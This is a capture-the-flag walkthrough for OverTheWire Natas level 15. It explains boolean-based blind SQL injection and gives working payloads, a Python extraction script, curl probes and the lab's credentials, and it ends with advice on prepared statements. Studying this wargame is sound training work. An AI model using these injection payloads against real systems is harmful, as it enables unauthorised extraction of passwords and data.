---
title: "OverTheWire Natas — Level 14 → 15"
description: "A step by step tutorial for OverTheWire Natas Level 14 → 15."
pubDate: "2024-03-13"
slug: "overTheWire-Natas-Level-14-to-15"
category: "Web"
series: "natas"
seriesOrder: 15
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "sql-injection", "automation"]
officialUrl: "https://overthewire.org/wargames/natas/natas15.html"
comments: true
readingTime: 5
---

## Login

URL: <http://natas15.natas.labs.overthewire.org>  
Credentials: **natas15:SdqIqBsFcz3yotlNYErZSZwblkm0lrvx**

```bash
# Using curl (optional):
curl -u natas15:SdqIqBsFcz3yotlNYErZSZwblkm0lrvx http://natas15.natas.labs.overthewire.org/
```

![homepage](/assets/images/natas/level-14-to-15/homepage.jpg)

---

## Task

Unlike level 14, this login form does **not leak the password directly** or drop you into an authenticated branch on a simple `OR 1=1`. Instead, the page behaves like a username-lookup endpoint whose only feedback is one of two static strings:

* “This user exists.”
* “This user doesn’t exist.”

Nothing from the database row is ever echoed back, and SQL errors are suppressed. That single-bit difference in the HTTP body is all we need — we’re dealing with a classic **boolean-based blind SQL injection**.

---

## A little bit of Theory

Looking at the server-side logic explains why the page behaves as a 1-bit oracle:

```php
$query = "SELECT * from users where username=\"".$_REQUEST["username"]."\"";
```

When PHP passes that concatenated string to MySQL, it checks `mysql_num_rows($res) > 0` and prints one of the two messages based solely on whether **at least one row** came back.

```text
POST username = natas16" AND password LIKE BINARY "a%" #
       │
       ▼
PHP concatenates raw input into SQL string
       │
       ▼
MySQL parses AST:
  WHERE username="natas16" AND password LIKE BINARY "a%" #"
       │
       ├── Match (≥ 1 row) ──▶ "This user exists."      (bit = 1)
       └── Empty (0 rows)  ──▶ "This user doesn't exist." (bit = 0)
```

Two MySQL details make or break this injection:

1. **Case sensitivity via `BINARY`:** By default, MySQL string columns often use a case-insensitive collation such as `latin1_swedish_ci` or `utf8_general_ci` (the `_ci` suffix stands for *case-insensitive*). Under a `_ci` collation, `password LIKE "a%"` returns `TRUE` for both `a...` and `A...`, which scrambles a mixed-case password. Adding `BINARY` casts the comparison to raw bytes so `'a'` (`0x61`) and `'A'` (`0x41`) are treated as distinct.
2. **Comment syntax (`#` vs `-- `):** Everything after `#` in MySQL comments out the trailing `"` left over from PHP's query template. (If you prefer `--`, MySQL strictly requires trailing whitespace after `--`, whereas `#` works immediately.) Note also that in `LIKE`, `%` and `_` act as wildcards — safe here because Natas passwords are strictly alphanumeric `[a-zA-Z0-9]`, though in real-world engagements against arbitrary secrets you'd want `SUBSTRING()` + `ASCII()` instead.

Because every query answers one yes/no question about the `natas16` row, we can walk character by character from index 1 to 32 and reconstruct the secret.

---

## Solution

### Step 1: Build and verify a single probe

Before writing a loop, always verify the boolean oracle manually so you know both branches behave as expected. Inject into `username` with:

```sql
natas16" AND password LIKE BINARY "a%" #
```

On a quick sanity check with `"%"` (which matches anything), the page responds with `"This user exists."`, confirming that `natas16` is in the `users` table and our comment syntax cleanly closes the query.

![user](/assets/images/natas/level-14-to-15/user.jpg)

### Step 2: Automate with Python

```python
import requests
import sys
from string import ascii_lowercase, ascii_uppercase, digits

url = "http://natas15.natas.labs.overthewire.org/"
charset = ascii_lowercase + ascii_uppercase + digits
sqli = 'natas16" AND password LIKE BINARY "'

s = requests.Session()
s.auth = ('natas15', 'SdqIqBsFcz3yotlNYErZSZwblkm0lrvx')

password = ""
while len(password) < 32:
    for char in charset:
        r = s.post(url, data={"username": sqli + password + char + "%"})
        if "This user exists" in r.text:
            sys.stdout.write(char)
            sys.stdout.flush()
            password += char
            break
```

How the script moves through the search space:

* `requests.Session()` keeps a single HTTP Keep-Alive TCP connection open across all requests instead of paying a fresh TCP + Basic Auth handshake cost roughly 1,000 times.
* Notice the payload omits `#` at the end because `s.post` appends nothing after `%`, and we leave the closing quote for PHP's trailing `"` (`...LIKE BINARY "<guess>%"`). Either closing the quote + `#` or letting PHP's own `"` close the string works cleanly.
* Whenever `"This user exists"` appears, we flush the character straight to stdout so progress streams live, append it to `password`, and `break` out to the next position.

![output](/assets/images/natas/level-14-to-15/output.jpg)

### Alternative: Binary search with `ASCII(SUBSTRING(...))`

Scanning 62 characters linearly averages ~31 requests per position (~1,000 requests total). If you want to cut traffic by roughly 4×, binary-search each position's ASCII code (`48..122`) using:

```sql
natas16" AND ASCII(SUBSTRING(password, 1, 1)) > 85 #
```

That resolves each character in at most 7 requests (`⌈log₂(75)⌉`), bringing the whole 32-character dump down to ~224 requests — and it handles `%`, `_`, or punctuation without `LIKE` wildcard collisions. You can also quick-check a single probe from the terminal with `curl`:

```bash
curl -s -u natas15:SdqIqBsFcz3yotlNYErZSZwblkm0lrvx \
  --data-urlencode 'username=natas16" AND password LIKE BINARY "h%" #' \
  http://natas15.natas.labs.overthewire.org/ | grep -o "This user [^<]*"
```

---

## Password

```
hPkjKYviLQctEW33QmuXL6eDVfMW4sGo
```

---

**Troubleshooting**

* **Script prints nothing?** → Double-check your HTTP Basic Auth credentials (`s.auth`) and verify the target returns HTTP 200 rather than 401.
* **Always “user doesn’t exist”?** → Check quote balance and wildcard placement; if you manually added a closing `"` without `#`, MySQL sees an unclosed trailing quote from PHP and throws a syntax error (which still renders as the false branch).
* **Upper/lowercase characters swapped?** → Make sure `BINARY` is present; without it, `"H%"` matches `"h%"` and your script will extract an all-lowercase bogus password.
* **Infinite loop at < 32 chars?** → If `for char in charset:` finishes without a hit (e.g., transient network drop), add an `else:` clause that raises or retries instead of looping forever on the same prefix.

---

## Why this matters in production

Hiding SQL error messages and omitting query columns from the HTTP response does **not** neutralize SQL injection. Whenever application behavior diverges even by a single word, status code, or redirect depending on a query's truth value, attackers can extract arbitrary tables bit by bit — and tools like `sqlmap` automate that extraction in seconds. The real fix is structural: use **parameterized queries (prepared statements)** via `PDO` or `mysqli_prepare` so user input is bound strictly as a literal value in the wire protocol and can never alter the SQL parse tree.

---

**Great job 🎉** You just executed a **boolean-based blind SQL injection** to leak the entire password for **natas16**.

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
